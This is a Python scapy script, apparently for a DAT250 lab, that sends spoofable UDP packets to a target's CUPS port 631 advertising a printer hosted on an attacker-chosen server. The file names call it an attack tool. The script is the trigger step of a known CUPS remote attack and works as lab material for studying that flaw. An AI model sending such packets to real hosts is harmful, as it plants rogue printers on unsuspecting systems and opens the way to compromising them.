#!/usr/bin/env python3

import argparse
import logging
import time
from pathlib import Path

from scapy.all import IP, UDP, Raw, send, wrpcap


def build_packet(
    target,
    printer_ip,
    printer_port,
    printer_name,
    location,
    info,
    source_ip=None,
):
    printer_uri = (
        f"http://{printer_ip}:{printer_port}"
        f"/printers/{printer_name}"
    )

    payload = (
        f'0 3 {printer_uri} "{location}" "{info}"'
    ).encode()

    ip_layer = IP(dst=target)

    if source_ip:
        ip_layer.src = source_ip

    return ip_layer / UDP(sport=40000, dport=631) / Raw(load=payload)


def main():
    parser = argparse.ArgumentParser(
        description="Benign CUPS printer-discovery advertiser"
    )

    parser.add_argument("--target", required=True)
    parser.add_argument("--printer-ip", required=True)
    parser.add_argument("--printer-port", type=int, default=8631)
    parser.add_argument("--printer-name", default="DAT250_Lab_Printer")
    parser.add_argument("--location", default="DAT250 isolated lab")
    parser.add_argument("--info", default="Authorized test printer")
    parser.add_argument("--source-ip")
    parser.add_argument("--count", type=int, default=1)
    parser.add_argument("--interval", type=float, default=1.0)
    parser.add_argument(
        "--pcap",
        default="pcap_files/attack_tool.pcap",
    )
    parser.add_argument(
        "--log",
        default="logs/cups_attack.log",
    )

    args = parser.parse_args()

    Path(args.pcap).parent.mkdir(parents=True, exist_ok=True)
    Path(args.log).parent.mkdir(parents=True, exist_ok=True)

    logging.basicConfig(
        filename=args.log,
        level=logging.INFO,
        format="%(asctime)s %(levelname)s %(message)s",
    )

    packets = []

    for number in range(args.count):
        packet = build_packet(
            target=args.target,
            printer_ip=args.printer_ip,
            printer_port=args.printer_port,
            printer_name=args.printer_name,
            location=args.location,
            info=args.info,
            source_ip=args.source_ip,
        )

        packets.append(packet)

        logging.info(
            "sent discovery target=%s printer=%s port=%s name=%s",
            args.target,
            args.printer_ip,
            args.printer_port,
            args.printer_name,
        )

        print(packet.show(dump=True))
        send(packet, verbose=False)

        if number + 1 < args.count:
            time.sleep(args.interval)

    wrpcap(args.pcap, packets)

    print(f"[+] Sent {len(packets)} discovery packet(s)")
    print(f"[+] Saved packet capture to {args.pcap}")
    print(f"[+] Saved log to {args.log}")


if __name__ == "__main__":
    main()

